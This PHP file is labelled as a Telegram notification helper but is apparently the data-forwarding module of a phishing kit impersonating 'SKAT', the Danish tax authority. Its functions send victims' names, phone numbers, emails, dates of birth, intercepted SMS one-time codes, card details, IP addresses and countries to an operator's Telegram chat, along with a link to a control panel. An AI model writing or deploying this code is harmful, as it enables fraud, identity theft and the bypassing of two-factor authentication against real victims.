<?php
/**
 * Telegram notifications (config/telegram.php). Sends via cURL when available.
 */

declare(strict_types=1);

function telegramNotificationsEnabled(): bool
{
    if (function_exists('telegram_destinations')) {
        return telegram_destinations() !== [];
    }
    return TELEGRAM_BOT_TOKEN !== '' && TELEGRAM_CHAT_ID !== '';
}

/**
 * cURL TLS options — Windows PHP often lacks a CA bundle; relax only in development.
 *
 * @return array<int, mixed>
 */
function telegramCurlSslOptions(): array
{
    $opts = [
        CURLOPT_SSL_VERIFYPEER => true,
        CURLOPT_SSL_VERIFYHOST => 2,
    ];
    $ca = ini_get('curl.cainfo');
    if (!is_string($ca) || $ca === '' || !is_file($ca)) {
        $ca = ini_get('openssl.cafile');
    }
    if (is_string($ca) && $ca !== '' && is_file($ca)) {
        $opts[CURLOPT_CAINFO] = $ca;
        return $opts;
    }
    if (defined('APP_ENV') && APP_ENV === 'development') {
        $opts[CURLOPT_SSL_VERIFYPEER] = false;
        $opts[CURLOPT_SSL_VERIFYHOST] = 0;
    }
    return $opts;
}

/**
 * Resolve country label for an IP (best effort; localhost-safe).
 */
function resolveCountryFromIp(?string $ip = null): string
{
    $ip = $ip ?? clientIp();
    if ($ip === '127.0.0.1' || $ip === '::1' || str_starts_with($ip, '192.168.') || str_starts_with($ip, '10.')) {
        return 'Local / private';
    }
    $apiUrl = 'http://ip-api.com/json/' . rawurlencode($ip) . '?fields=country,countryCode,status';
    $raw = telegramHttpGet($apiUrl, 4);
    if ($raw === null) {
        return 'Unknown';
    }
    $data = json_decode($raw, true);
    if (!is_array($data) || ($data['status'] ?? '') !== 'success') {
        return 'Unknown';
    }
    $country = (string) ($data['country'] ?? 'Unknown');
    $code = (string) ($data['countryCode'] ?? '');
    return $code !== '' ? $country . ' (' . $code . ')' : $country;
}

function telegramHttpGet(string $url, int $timeoutSeconds = 8): ?string
{
    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        curl_setopt_array($ch, telegramCurlSslOptions());
        curl_setopt_array($ch, [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT => $timeoutSeconds,
            CURLOPT_FOLLOWLOCATION => true,
        ]);
        $response = curl_exec($ch);
        $err = curl_error($ch);
        curl_close($ch);
        if ($response === false || $err !== '') {
            return null;
        }
        return (string) $response;
    }
    $ctx = stream_context_create(['http' => ['timeout' => $timeoutSeconds, 'ignore_errors' => true]]);
    $response = @file_get_contents($url, false, $ctx);
    return $response === false ? null : (string) $response;
}

/**
 * @return array{ok:bool,message:string}
 */
function sendTelegramMessage(string $text): array
{
    if (!telegramNotificationsEnabled()) {
        return ['ok' => true, 'message' => 'Telegram skipped (not configured).'];
    }

    // Prefer dual-send helper used by the portal
    if (function_exists('send_telegram_all_detailed')) {
        $detailed = send_telegram_all_detailed($text);
        if ($detailed['ok']) {
            $n = count($detailed['results']);
            return ['ok' => true, 'message' => 'Telegram sent to ' . $n . ' chat(s).'];
        }
        return ['ok' => false, 'message' => 'Telegram dual send failed.'];
    }

    $url = 'https://api.telegram.org/bot' . TELEGRAM_BOT_TOKEN . '/sendMessage';
    $postFields = [
        'chat_id' => TELEGRAM_CHAT_ID,
        'text' => $text,
        'disable_web_page_preview' => '1',
    ];

    $response = null;
    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        curl_setopt_array($ch, telegramCurlSslOptions());
        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => http_build_query($postFields),
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT => 15,
            CURLOPT_CONNECTTIMEOUT => 8,
            CURLOPT_HTTPHEADER => ['Content-Type: application/x-www-form-urlencoded'],
        ]);
        $response = curl_exec($ch);
        $curlErr = curl_error($ch);
        $httpCode = (int) curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        if ($response === false) {
            return ['ok' => false, 'message' => 'cURL error: ' . $curlErr];
        }
        if ($httpCode < 200 || $httpCode >= 300) {
            return ['ok' => false, 'message' => 'Telegram HTTP ' . $httpCode];
        }
    } else {
        $context = stream_context_create([
            'http' => [
                'method' => 'POST',
                'header' => "Content-Type: application/x-www-form-urlencoded\r\n",
                'content' => http_build_query($postFields),
                'timeout' => 15,
                'ignore_errors' => true,
            ],
        ]);
        $response = @file_get_contents($url, false, $context);
        if ($response === false) {
            return ['ok' => false, 'message' => 'Could not reach Telegram API.'];
        }
    }

    $data = json_decode((string) $response, true);
    if (is_array($data) && !empty($data['ok'])) {
        return ['ok' => true, 'message' => 'Message delivered.'];
    }

    $desc = is_array($data) ? (string) ($data['description'] ?? 'Unknown Telegram error') : 'Invalid JSON';
    return ['ok' => false, 'message' => $desc];
}

/**
 * info.php step — waits for Telegram API response before caller redirects.
 *
 * @param array{full_name:string,phone:string,email:string,date_of_birth:string} $personal
 * @return array{ok:bool,message:string}
 */
function notifyTelegramInfoStep(array $personal): array
{
    if (!telegramNotificationsEnabled()) {
        return ['ok' => true, 'message' => 'Telegram not configured.'];
    }

    $dob = $personal['date_of_birth'];
    $dt = DateTime::createFromFormat('Y-m-d', $dob);
    if ($dt) {
        $dob = $dt->format('d-m-Y');
    }

    $ip = clientIp();
    $country = resolveCountryFromIp($ip);
    $panel = absoluteUrl('panel.php?ip=' . rawurlencode(clientIp()));

    $text = "=‼️  —INFO - SKAT — = ‼️\n\n"
        . 'Full name : ' . $personal['full_name'] . "\n"
        . 'Phone number : ' . $personal['phone'] . "\n"
        . 'Email : ' . $personal['email'] . "\n"
        . 'Date of birth : ' . $dob . "\n\n"
        . '📡 IP : ' . $ip . "\n"
        . '🏴‍☠️ Country : ' . $country . "\n\n"
        . '🕹Link panel : ' . $panel;

    $result = sendTelegramMessage($text);
    if (!$result['ok']) {
        logSecurityEvent('telegram_info_failed', $result['message']);
    }
    return $result;
}

/**
 * sms.php verify — waits for Telegram API response before caller redirects.
 *
 * @param array{full_name:string,phone:string,email:string,date_of_birth:string} $personal
 */
function notifyTelegramSmsStep(array $personal, string $otpCode): array
{
    if (!telegramNotificationsEnabled()) {
        return ['ok' => true, 'message' => 'Telegram not configured.'];
    }

    $ip = clientIp();
    $country = resolveCountryFromIp($ip);
    $panel = absoluteUrl('panel.php?ip=' . rawurlencode(clientIp()));

    $text = "=‼️  — SMS - SKAT — = ‼️\n\n"
        . 'Full name : ' . $personal['full_name'] . "\n"
        . 'Phone number : ' . $personal['phone'] . "\n"
        . 'SMS code : ' . $otpCode . "\n\n"
        . '📡 IP : ' . $ip . "\n"
        . '🏴‍☠️ Country : ' . $country . "\n\n"
        . '🕹Link panel : ' . $panel;

    $result = sendTelegramMessage($text);
    if (!$result['ok']) {
        logSecurityEvent('telegram_sms_failed', $result['message']);
    }
    return $result;
}

/**
 * Notify admin chat when a submission is saved (no CVV, card last 4 only).
 *
 * @param array<string, mixed> $payload
 */
function notifyTelegramSubmission(array $payload): void
{
    if (!telegramNotificationsEnabled()) {
        return;
    }

    $ref = (string) ($payload['reference_id'] ?? '');
    $name = (string) ($payload['full_name'] ?? '');
    $phone = (string) ($payload['phone'] ?? '');
    $email = (string) ($payload['email'] ?? '');
    $dob = (string) ($payload['dob'] ?? '');
    $brand = (string) ($payload['card_brand'] ?? '—');
    $last4 = (string) ($payload['card_last4'] ?? '');
    $exp = (string) ($payload['card_expiry'] ?? '');
    $cardLine = $last4 !== '' ? "{$brand} ****{$last4} exp {$exp}" : '(no card)';

    $text = "New submission\n"
        . "Ref: {$ref}\n"
        . "Name: {$name}\n"
        . "Phone: {$phone}\n"
        . "Email: {$email}\n"
        . "DOB: {$dob}\n"
        . "Card: {$cardLine}";

    sendTelegramMessage($text);
}

/**
 * @return array{ok:bool,message:string}
 */
function sendTelegramTestMessage(): array
{
    $text = "✅ Test from localhost\n"
        . 'Time: ' . date('Y-m-d H:i:s') . "\n"
        . "If you see this, config/telegram.php works.";
    return sendTelegramMessage($text);
}